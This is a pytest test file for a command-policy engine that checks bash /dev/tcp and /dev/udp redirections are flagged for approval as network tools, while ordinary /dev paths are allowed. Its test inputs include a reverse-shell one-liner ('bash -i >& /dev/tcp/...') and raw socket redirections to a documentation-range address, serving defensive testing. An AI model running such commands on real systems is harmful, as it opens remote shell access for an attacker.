# SPDX-License-Identifier: AGPL-3.0-only
"""A bash /dev/tcp or /dev/udp redirection is a network connection: it asks like curl does (V7, sec-eripi)."""
import pytest

from code_runner.policy import Policy

P = Policy.load("")


@pytest.mark.parametrize("cmd", [
    "echo x > /dev/tcp/203.0.113.9/80",
    "exec 3<>/dev/tcp/203.0.113.9/80",
    "bash -i >& /dev/tcp/203.0.113.9/80 0>&1",
    "cat < /dev/udp/203.0.113.9/53",
])
def test_dev_tcp_asks(cmd):
    d = P.decide("bash", {"command": cmd})
    assert d.action == "ask" and d.reason == "network tool"


@pytest.mark.parametrize("cmd", ["cat < /dev/null", "ls > /dev/null 2>&1", "echo /dev/tcpdump-notes"])
def test_other_dev_paths_unaffected(cmd):
    assert P.decide("bash", {"command": cmd}).action == "allow"
